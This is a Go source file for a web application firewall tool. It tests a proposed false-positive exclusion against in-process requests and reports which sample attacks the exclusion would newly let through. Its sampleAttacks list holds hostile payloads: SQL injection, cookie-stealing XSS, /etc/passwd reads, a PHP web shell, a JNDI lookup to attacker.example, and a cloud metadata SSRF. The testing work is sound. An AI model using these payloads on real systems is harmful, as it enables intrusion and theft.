// Package fptunercheck tries an FP Tuner exclusion before an operator approves it.
// It sends the observed value, and sample attacks in its place, through the WAF
// with the exclusion. Nothing leaves the process.
package fptunercheck

import (
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"

	"tukuyomi/internal/waf"
	"tukuyomi/internal/wafmatch"
)

const (
	// StatusPasses: the observed value passes with the exclusion.
	StatusPasses = "passes"
	// StatusStillBlocked: another rule or variable still blocks it (BlockedBy).
	StatusStillBlocked = "still_blocked"
	// StatusNotReproduced: the observed value alone is not blocked without the
	// exclusion, so the check says nothing. The log can hold a shortened or hidden
	// value, or other parts of the request added to the score.
	StatusNotReproduced = "not_reproduced"
	// StatusUnavailable: the check cannot place a value in this variable.
	StatusUnavailable = "unavailable"

	// MaxTargets limits the rules of one exclusion.
	MaxTargets = 5

	maxMatchedBytes = 2048
)

// Target is a rule that stops inspecting a variable.
type Target struct {
	RuleID   int    `json:"rule_id"`
	Variable string `json:"matched_variable"`
}

type Event struct {
	Method string
	Host   string
	Path   string
	Query  string
	Value  string
	Target Target
}

type Result struct {
	Status string `json:"status"`
	// Targets starts with the one of the event. The others matched the same value in
	// the same variable and would block it next.
	Targets   []Target `json:"excluded"`
	BlockedBy *Target  `json:"blocked_by,omitempty"`
	// NewlyAllowed names the sample attacks that the WAF blocks in this variable now
	// and would let pass with the exclusion.
	NewlyAllowed []string `json:"newly_allowed_attacks,omitempty"`
	// AttacksTried is false for a variable that no attack can replace alone, such as
	// the whole URI.
	AttacksTried bool `json:"attacks_tried"`
}

// ErrExclusionRejected: the WAF does not load the rules with the exclusion.
var ErrExclusionRejected = errors.New("the exclusion cannot be added to the rules")

// Build returns the WAF with an exclusion for the targets, or as it is for none.
type Build func(targets []Target) (waf.Engine, error)

var sampleAttacks = []struct{ name, value string }{
	{"SQL injection: always true", "1' or '1'='1' -- "},
	{"SQL injection: UNION SELECT", "1 union select username, password from users"},
	{"XSS: script element", "<script>alert(document.cookie)</script>"},
	{"XSS: event handler", `"><img src=x onerror=alert(1)>`},
	{"path traversal", "../../../../etc/passwd"},
	{"shell command", "$(cat /etc/passwd)"},
	{"PHP code", "<?php system($_GET['c']) ?>"},
	{"Java JNDI lookup", "${jndi:ldap://attacker.example/a}"},
	{"SSRF: cloud metadata", "http://169.254.169.254/latest/meta-data/"},
}

// Run tries the exclusion of event.Target and extends it by the rules that would
// block the same value in the same variable next.
func Run(event Event, build Build) (Result, error) {
	result := Result{Status: StatusUnavailable, Targets: []Target{event.Target}}
	requests, replaceable := observedRequests(event)
	if len(requests) == 0 {
		return result, nil
	}

	base, err := build(nil)
	if err != nil {
		return result, err
	}
	reproduced := requests[:0:0]
	for _, request := range requests {
		decision, err := inspect(base, request, event.Value)
		if err != nil {
			return result, err
		}
		if decision.Interruption != nil && matchedRule(decision, event.Target.RuleID) {
			reproduced = append(reproduced, request)
		}
	}
	if len(reproduced) == 0 {
		result.Status = StatusNotReproduced
		return result, nil
	}

	var tried waf.Engine
	for {
		if tried, err = build(result.Targets); err != nil {
			return result, fmt.Errorf("%w: %v", ErrExclusionRejected, err)
		}
		blockedBy, err := firstBlock(tried, reproduced, event.Value)
		if err != nil {
			return result, err
		}
		if blockedBy == nil {
			result.Status = StatusPasses
			break
		}
		if !canExtend(result.Targets, *blockedBy) {
			result.Status = StatusStillBlocked
			result.BlockedBy = blockedBy
			break
		}
		result.Targets = append(result.Targets, *blockedBy)
	}

	if replaceable {
		if result.NewlyAllowed, err = newlyAllowed(base, tried, reproduced); err != nil {
			return result, err
		}
		result.AttacksTried = true
	}
	return result, nil
}

// canExtend keeps the exclusion on the variable of the event.
func canExtend(targets []Target, next Target) bool {
	if next.RuleID <= 0 || len(targets) >= MaxTargets || !sameVariable(targets[0].Variable, next.Variable) {
		return false
	}
	for _, target := range targets {
		if target.RuleID == next.RuleID && target.Variable == next.Variable {
			return false
		}
	}
	return true
}

func newlyAllowed(base, tried waf.Engine, requests []requestFunc) ([]string, error) {
	var names []string
	for _, attack := range sampleAttacks {
		for _, request := range requests {
			before, err := inspect(base, request, attack.value)
			if err != nil {
				return nil, err
			}
			if before.Interruption == nil {
				continue
			}
			after, err := inspect(tried, request, attack.value)
			if err != nil {
				return nil, err
			}
			if after.Interruption == nil {
				names = append(names, attack.name)
				break
			}
		}
	}
	return names, nil
}

func firstBlock(engine waf.Engine, requests []requestFunc, value string) (*Target, error) {
	for _, request := range requests {
		decision, err := inspect(engine, request, value)
		if err != nil {
			return nil, err
		}
		if decision.Interruption == nil {
			continue
		}
		primary, _ := wafmatch.SelectPrimary(decision.Matches, decision.Interruption.RuleID, maxMatchedBytes)
		if primary.RuleID == 0 {
			return &Target{RuleID: decision.Interruption.RuleID}, nil
		}
		return &Target{RuleID: primary.RuleID, Variable: primary.Variable}, nil
	}
	return nil, nil
}

func inspect(engine waf.Engine, request requestFunc, value string) (waf.Decision, error) {
	decision, err := engine.InspectRequest(request(value))
	if err != nil {
		return decision, fmt.Errorf("try the exclusion: %w", err)
	}
	return decision, nil
}

func matchedRule(decision waf.Decision, ruleID int) bool {
	for _, match := range decision.Matches {
		if match.RuleID == ruleID {
			return true
		}
	}
	return false
}

// sameVariable also takes ARGS:q and ARGS_GET:q, which rules name differently, for the
// same.
func sameVariable(a, b string) bool {
	aName, aKey, _ := strings.Cut(a, ":")
	bName, bKey, _ := strings.Cut(b, ":")
	return aKey == bKey && (aName == bName || isArgument(aName) && isArgument(bName))
}

func isArgument(name string) bool {
	return name == "ARGS" || name == "ARGS_GET" || name == "ARGS_POST"
}

// requestFunc returns a request with the value in the variable of the event.
type requestFunc func(value string) *http.Request

// observedRequests returns the ways in which a client can have sent the value, and
// whether another value can take its place.
func observedRequests(event Event) (requests []requestFunc, replaceable bool) {
	name, key, _ := strings.Cut(event.Target.Variable, ":")
	switch {
	case isArgument(name) && key != "":
		if name == "ARGS_POST" || name == "ARGS" && hasBody(event.Method) && !queryHas(event.Query, key) {
			return []requestFunc{func(value string) *http.Request {
				return formRequest(event, url.QueryEscape(key)+"="+url.QueryEscape(value))
			}}, true
		}
		plus := func(value string) *http.Request {
			return newRequest(event, url.QueryEscape(key)+"="+url.QueryEscape(value))
		}
		if !strings.Contains(event.Value, " ") {
			return []requestFunc{plus}, true
		}
		// REQUEST_URI shows a space as "+" or " ", depending on the client.
		return []requestFunc{plus, func(value string) *http.Request {
			return newRequest(event, url.QueryEscape(key)+"="+strings.ReplaceAll(url.QueryEscape(value), "+", "%20"))
		}}, true
	case name == "REQUEST_COOKIES" && key != "" && !strings.ContainsAny(event.Value, ";\r\n"):
		return []requestFunc{func(value string) *http.Request {
			req := newRequest(event, "")
			req.Header.Set("Cookie", key+"="+value)
			return req
		}}, true
	case name == "REQUEST_HEADERS" && key != "" && !strings.EqualFold(key, "Host"):
		return []requestFunc{func(value string) *http.Request {
			req := newRequest(event, "")
			req.Header.Set(key, value)
			return req
		}}, true
	case name == "REQUEST_METHOD" && event.Value != "" && !strings.ContainsAny(event.Value, " \t\r\n"):
		return []requestFunc{func(string) *http.Request {
			req := newRequest(event, "")
			req.Method = event.Value
			return req
		}}, false
	case name == "REQUEST_FILENAME" || name == "REQUEST_BASENAME":
		return []requestFunc{func(string) *http.Request { return newRequest(event, "") }}, false
	case name == "QUERY_STRING" || name == "REQUEST_URI" || name == "REQUEST_URI_RAW":
		query, ok := event.Value, true
		if name != "QUERY_STRING" {
			_, query, ok = strings.Cut(event.Value, "?")
		}
		if !ok {
			query = ""
		}
		return []requestFunc{func(string) *http.Request { return newRequest(event, escapeQuery(query)) }}, false
	default:
		return nil, false
	}
}

func hasBody(method string) bool {
	return method != http.MethodGet && method != http.MethodHead
}

// queryHas looks for the name only: the log can hide the values.
func queryHas(query, key string) bool {
	for _, pair := range strings.Split(query, "&") {
		name, _, _ := strings.Cut(pair, "=")
		if decoded, err := url.QueryUnescape(name); err == nil && decoded == key {
			return true
		}
	}
	return false
}

// escapeQuery escapes what cannot stand in a request target. REQUEST_URI holds the
// decoded text.
func escapeQuery(query string) string {
	var b strings.Builder
	for i := 0; i < len(query); i++ {
		if c := query[i]; c <= ' ' || c >= 0x7f || strings.IndexByte("\"#<>\\^`{|}", c) >= 0 {
			fmt.Fprintf(&b, "%%%02X", c)
		} else {
			b.WriteByte(c)
		}
	}
	return b.String()
}

func newRequest(event Event, rawQuery string) *http.Request {
	return &http.Request{
		Method: event.Method,
		URL:    &url.URL{Path: event.Path, RawQuery: rawQuery},
		Proto:  "HTTP/1.1", ProtoMajor: 1, ProtoMinor: 1,
		Host: event.Host,
		// What a browser sends anyway. CRS adds to the score without them.
		Header: http.Header{"User-Agent": {"Mozilla/5.0"}, "Accept": {"*/*"}},
		Body:   http.NoBody,
	}
}

func formRequest(event Event, form string) *http.Request {
	req := newRequest(event, "")
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Body = io.NopCloser(strings.NewReader(form))
	req.ContentLength = int64(len(form))
	return req
}
